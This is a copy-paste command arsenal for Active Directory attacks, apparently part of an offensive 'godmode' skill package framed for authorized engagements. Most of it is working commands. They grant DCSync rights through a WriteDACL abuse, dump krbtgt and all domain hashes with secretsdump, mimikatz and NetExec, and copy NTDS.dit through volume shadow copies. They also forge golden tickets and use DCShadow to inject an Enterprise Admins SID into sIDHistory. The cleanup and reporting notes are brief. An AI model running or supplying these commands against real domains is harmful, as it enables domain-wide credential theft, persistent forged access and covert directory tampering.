# DCSync / DCShadow Command Arsenal — `godmode-dcsync-dcshadow`

Full copy-paste command set for authorized AD engagements. DCSync of krbtgt enables golden-ticket persistence; DCShadow writes directly into the directory — pull the minimum, revert DCShadow precisely, coordinate krbtgt handling with the client. `SKILL.md` carries the methodology.

Replace `domain.local`, `DC_IP`, `dc.domain.local`, `admin`, `attacker`, `pass`, NTLM hashes, SIDs as needed.

---

## 1. Enumerate replication rights (who can DCSync)

```powershell
# PowerView: principals with replication rights on the domain object
Get-DomainObjectAcl -SearchBase "DC=domain,DC=local" -ResolveGUIDs |
  ?{ $_.ObjectAceType -match 'Replication-Get-Changes' } |
  select SecurityIdentifier,ObjectAceType
```

```bash
# Replication GUIDs: DS-Replication-Get-Changes 1131f6aa-..., -All 1131f6ad-...
nxc ldap DC_IP -u user -p pass -M daclread -o TARGET=domain.local ACTION=read   # per-tooling
# bloodyAD: read the domain object's security descriptor
bloodyAD -u user -p pass -d domain.local --host DC_IP get object 'DC=domain,DC=local' --attr nTSecurityDescriptor
```

```cypher
// BloodHound: who has the DCSync edge (GetChanges + GetChangesAll) to the domain
MATCH (n)-[:DCSync|GetChanges|GetChangesAll]->(d:Domain) RETURN n.name, labels(n)
MATCH (o {owned:true})-[:DCSync]->(d:Domain) RETURN o.name
```

---

## 2. Grant yourself DCSync via WriteDACL at the domain root (chain from ACL abuse)

```bash
# bloodyAD: grant -> dump -> REVOKE
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add dcsync attacker
secretsdump.py 'domain.local/attacker:pass'@DC_IP -just-dc-user krbtgt
bloodyAD -u attacker -p pass -d domain.local --host DC_IP remove dcsync attacker
# Impacket dacledit equivalent
dacledit.py -action write -rights DCSync -principal attacker -target-dn 'DC=domain,DC=local' 'domain.local/attacker:pass' -dc-ip DC_IP
dacledit.py -action remove -rights DCSync -principal attacker -target-dn 'DC=domain,DC=local' 'domain.local/attacker:pass' -dc-ip DC_IP
```

---

## 3. DCSync — Impacket secretsdump (the standard)

```bash
# Targeted: pull ONLY krbtgt (minimal, proves capability)
secretsdump.py 'domain.local/admin:Password!'@dc.domain.local -just-dc-user krbtgt
# Targeted: a specific account
secretsdump.py 'domain.local/admin:Password!'@DC_IP -just-dc-user Administrator
# Full domain dump (in-scope only) — NT hashes + Kerberos keys
secretsdump.py 'domain.local/admin:Password!'@DC_IP -just-dc
# Pass-the-hash
secretsdump.py -hashes :<NTLM> 'domain.local/admin'@DC_IP -just-dc-user krbtgt
# Kerberos auth (ccache)
secretsdump.py -k -no-pass 'domain.local/admin'@dc.domain.local -just-dc
# Include password history + last-set + reversible-cleartext where present
secretsdump.py 'domain.local/admin:Password!'@DC_IP -just-dc -history -pwd-last-set
# NTLM hashes only from NTDS (skip the Kerberos AES/DES keys). -just-dc already limits to NTDS
# and skips LSA/SAM; -just-dc-ntlm additionally drops the Kerberos keys from the output.
secretsdump.py 'domain.local/admin:Password!'@DC_IP -just-dc-ntlm
```

Output per account: `user:RID:LMhash:NThash:::` + `user:aes256-...`, `user:aes128-...`, `user:des-...`. The **krbtgt** line → golden tickets; **Administrator**/DA lines → immediate PtH.

---

## 4. DCSync — mimikatz (Windows, domain context)

```
mimikatz # lsadump::dcsync /domain:domain.local /user:krbtgt
mimikatz # lsadump::dcsync /domain:domain.local /user:Administrator
mimikatz # lsadump::dcsync /domain:domain.local /user:krbtgt /authuser:attacker /authdomain:domain /authpassword:pass   # alt creds
mimikatz # lsadump::dcsync /domain:domain.local /all /csv        # whole domain (loud; in-scope only)
```

---

## 5. DCSync — NetExec

```bash
nxc smb dc.domain.local -u admin -p 'Password!' --ntds            # DRSUAPI DCSync method (no DC code-exec)
nxc smb dc.domain.local -u admin -H <NTLM> --ntds --user krbtgt   # with a hash, single user
nxc smb dc.domain.local -u admin -p 'Password!' --ntds --enabled  # only enabled accounts
```

`--ntds` uses DRSUAPI by default — no code execution on the DC, no NTDS.dit copy.

---

## 6. NTDS.dit copy fallback (when DRSUAPI is blocked/monitored — louder on disk)

```bash
# NetExec VSS method: snapshot + copy NTDS.dit + SYSTEM hive, parse offline
nxc smb dc.domain.local -u admin -p 'Password!' --ntds vss
# Impacket secretsdump against a captured NTDS.dit + SYSTEM
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
# ntdsutil / vssadmin on the DC (Windows) then exfil the files
# (choose by what the client monitors: DRSUAPI 4662 vs on-disk VSS/file access)
```

---

## 7. krbtgt → golden ticket handoff (only if in scope)

```bash
# From secretsdump you now have: krbtgt NT hash + aes256 key + domain SID
# Prefer the AES256 key (RC4 golden tickets are a detection signal)
ticketer.py -aesKey <krbtgt-aes256> -domain-sid S-1-5-21-... -domain domain.local administrator
export KRB5CCNAME=administrator.ccache
# mechanics/OPSEC/detection live in godmode-ad-persistence
```

---

## 8. DCShadow — push stealthy directory changes (DA-level; revert precisely)

```
# Mimikatz, session 1 (SYSTEM) — stage (e.g. add Enterprise Admins SID to sidHistory)
mimikatz # !+
mimikatz # !processtoken
mimikatz # lsadump::dcshadow /object:targetUser /attribute:sIDHistory /value:S-1-5-21-...-519
# Mimikatz, session 2 (Domain Admin) — push
mimikatz # lsadump::dcshadow /push
```

**Cleanup is mandatory:** remove the rogue DC registration objects (`nTDSDSA`/server/SPNs) and revert the injected attribute. SID-history injection is out of scope by default — get written approval; see `godmode-ad-persistence`.

---

## 9. Post-exposure recommendations (report)

```bash
# If krbtgt was exposed: DOUBLE reset (with replication convergence between) invalidates golden tickets
# (documented guidance, not run by the operator) — a single reset does not.
```

---

## 10. Cleanup checklist

- **Revoke** any DCSync right you granted at the domain root.
- **Revert** every DCShadow-injected attribute; remove rogue DC objects; verify replication converged.
- Do not leave dumped hashes on disk; handle per data-handling rules.
- Recommend **double krbtgt reset** and DA password rotation if those were exposed.
